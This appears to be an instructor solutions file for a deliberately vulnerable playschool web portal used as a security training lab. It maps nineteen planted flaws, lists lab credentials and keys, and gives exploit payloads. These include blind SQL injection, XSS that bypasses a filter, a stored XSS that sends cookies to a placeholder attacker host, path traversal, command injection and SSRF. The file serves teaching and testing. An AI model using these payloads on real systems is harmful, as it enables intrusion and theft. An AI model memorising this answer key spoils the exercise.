# TinySteps Playschool: Instructor Solutions

**Instructor only. Do not commit this file to the public repository or share it with candidates.**

---

## 1. Credentials

| Role | Email | Password |
|---|---|---|
| Admin | admin@tinysteps.in | TinySteps@2024 |
| Staff | teacher.lead@tinysteps.in | TeachLead#2024 |
| Parent | deepa.m@gmail.com | Deepa@Parent1 |
| Parent | karthik.s@gmail.com | Karthik2024! |
| Parent | meera.r@yahoo.in | MeeraParent99 |
| Parent | arjun.p@gmail.com | ArjunDad2024 |
| Parent | nithya.k@gmail.com | NithyaMom2024 |

Internal service on `127.0.0.1:9000`: payment keys `cf_live_4Hk28xRpQn` / `cf_sec_b91eC3f8Gk72Yr5Wx`, SMS key `tl_8f3d2a0c9e1b`.

---

## 2. Vulnerability Matrix — Endpoint comparison with Wayfare

| # | Vulnerability | Wayfare endpoint | TinySteps endpoint |
|---|---|---|---|
| V01 | Blind SQLi | `GET /api/rides/promos/validate?code=` | `GET /api/fees/receipt?receipt_no=` |
| V02a | Reflected XSS | `GET /api/feedback/search?q=` | `GET /api/teachers/search?q=` |
| V02b | Stored XSS | `POST /api/feedback/ride/:id` | `POST /api/teachers/report/:id/comment` |
| V03 | Path Traversal | `GET /api/media?file=` | `GET /api/documents?file=` |
| V04 | CSRF | `GET /api/account/email?email=` | `GET /api/account/phone?phone=` |
| V05 | Directory Listing | `/logs/` | `/backups/` |
| V06 | Vulnerable jQuery | Same | Same |
| V07 | Self-signed SSL | Same | Same |
| V08 | Command Injection | `GET /api/ping?host=` | `GET /api/tools/dns?host=` |
| V09 | Clickjacking | Same | Same |
| V10 | Session Fixation | `wf_sid` cookie | `ts_sid` cookie |
| V11 | Error Handling | `POST /api/rides/estimate` | `POST /api/fees/calculate` |
| V12 | IDOR | `GET /api/rides/:id` | `GET /api/children/:id` |
| V13 | Login Automation | Same endpoint, different app | Same |
| V14 | Username Enum | Register (username taken) | Register (email taken) |
| V15 | No HttpOnly | `wf_sid` | `ts_sid` |
| V16 | Sensitive Logs | `/logs/wayfare-*.log` | `/backups/portal-*.log` |
| V17 | Broken Access | `GET /api/admin/drivers` | `GET /api/admin/enquiries` |
| V18 | Admin Creds | `_debug_note` in `/api/account/profile` | `_config` in `/api/account/profile` |
| V19 | SSRF | `POST /api/account/avatar` | `POST /api/account/child-photo` |

---

## 3. Vulnerability Details

### V01: Blind SQL Injection (CWE-89)
**File:** `server/src/routes/fees.js`, `GET /receipt`
**How:** Receipt number concatenated into SQL. Errors caught silently → blind.
**Validation:**
```
GET /api/fees/receipt?receipt_no=TS-REC-1001' AND 1=1 AND '1'='1   → {found:true}
GET /api/fees/receipt?receipt_no=TS-REC-1001' AND 1=2 AND '1'='1   → {found:false}
GET /api/fees/receipt?receipt_no=TS-REC-1001' AND SLEEP(2) AND '1'='1   → 2s delay
```

### V02a: Reflected XSS (CWE-79)
**File:** `server/src/routes/teachers.js`, `GET /search`
**Filter:** Blocks `<script>` and `alert`. Allows `<img>`.
**Validation:** `GET /api/teachers/search?q=<img src=x onerror=confirm(1)>`

### V02b: Stored XSS (CWE-79)
**File:** `server/src/routes/teachers.js`, `POST /report/:id/comment`
**How:** Comments rendered with `dangerouslySetInnerHTML` on child detail page.
**Validation:** Post comment: `Great update! <img src=x onerror="fetch('http://ATTACKER:8000/?c='+document.cookie)">`

### V03: Path Traversal (CWE-22)
**File:** `server/src/routes/system.js`, `GET /documents`
**How:** Strips first `../` only. Only /etc/passwd and /etc/hosts readable.
**Validation:** `GET /api/documents?file=../../../../../../etc/passwd` (6× `../` in Docker)

### V04: CSRF (CWE-352)
**File:** `server/src/routes/account.js`, `router.all('/phone')`
**How:** Phone change accepts GET without CSRF token.
**Validation:** `<img src="http://LAB:8080/api/account/phone?phone=9999999999">`

### V05: Directory Listing (CWE-548)
**Location:** `/backups/` — exposed via `serve-index`.

### V06: Vulnerable jQuery (CWE-1035)
**File:** `/vendor/jquery-1.12.4.min.js`

### V07: Self-Signed SSL Certificate
**Location:** HTTPS:443 with cert issued to `CN=tinysteps.local`

### V08: OS Command Injection (CWE-77)
**File:** `server/src/routes/system.js`, `GET /tools/dns`
**How:** Uses `nslookup` instead of Wayfare's `ping`. Same allow-list: id, whoami, pwd, uname.
**Validation:** `GET /api/tools/dns?host=localhost;id` → `uid=0(root)`

### V09: Clickjacking (CWE-1021)
No X-Frame-Options or frame-ancestors CSP on any response.

### V10: Session Fixation (CWE-384)
**Cookie:** `ts_sid` — accepts client-set values, not regenerated at login.

### V11: Improper Error Handling (CWE-209)
**File:** `server/src/routes/fees.js`, `POST /calculate` (public, no auth required)
**Validation:** `POST /api/fees/calculate {"program":"invalid"}` → stack trace leaked

### V12: IDOR (CWE-639)
**File:** `server/src/routes/children.js`, `GET /:id`
**How:** Any parent can view any child's profile by ID, including parent contact info.
**Validation:** As parent deepa (parent_id=3), access `GET /api/children/5` → returns child of parent_id=6

### V13: Login Automation (CWE-307)
No rate limiting on `POST /api/auth/login`.

### V14: Username Enumeration (CWE-204)
**File:** `server/src/routes/auth.js`, `POST /register`
**How:** Says `"The email "deepa.m@gmail.com" is already registered"` vs generic errors.

### V15: Cookie without HttpOnly (CWE-1004)
`ts_sid` cookie has no HttpOnly flag. `document.cookie` reads it.

### V16: Sensitive Information in Logs (CWE-532)
**File:** `server/backups/portal-2026-11.log`
**Contains:** `deepa.m@gmail.com` / `Deepa@Parent1` and `karthik.s@gmail.com` / `Karthik2024!`

### V17: Broken Access Control (CWE-285)
**File:** `server/src/routes/admin.js`
**How:** `GET /api/admin/enquiries` only checks `requireAuth`. All other admin routes need `requireAdmin`.
**Impact:** Any parent sees all admission enquiries with names, emails and phone numbers.

### V18: Admin Credentials in API Response (CWE-615)
**File:** `server/src/routes/account.js`, `GET /profile`
**How:** `_config` field contains `<!-- portal admin: admin@tinysteps.in / TinySteps@2024 -->`. Only visible to authenticated users inspecting the JSON in network tab or proxy.

### V19: SSRF (CWE-918)
**File:** `server/src/routes/account.js`, `POST /child-photo`
**How:** Fetches any URL to set a child's photo. Leaks body if not an image.
**Validation:** `POST /api/account/child-photo {"child_id":1,"url":"http://127.0.0.1:9000/v1/config"}` → payment keys

---

## 4. Discovery paths for API-only endpoints

| Endpoint | In SecLists common.txt? | Error reveals |
|---|---|---|
| `/api/documents` | ✅ | `file parameter is required` |
| `/api/tools/dns` | ✅ (via `/api/tools/`) | `host parameter is required` |
| `/api/health` | ✅ | Service version |
| `/backups/` | ✅ | File listing |
| `/api/admin/enquiries` | Via `/api/admin/` | Returns data to any parent |

---

## 5. Suggested exercises

| Level | Exercise |
|---|---|
| Beginner | Find the directory listing; read the logs for credentials; find the self-signed cert; enumerate emails via register |
| Intermediate | Discover blind SQLi in fee receipts; bypass XSS filter with `<img>`; find the IDOR in child profiles; brute-force login |
| Advanced | Fuzz `/api/` to find `/documents` and `/tools/dns`; reach internal service via child-photo SSRF; chain session fixation with stored XSS |
| Reporting | Write each finding with CWE, CVSS, proof request, impact and fix |
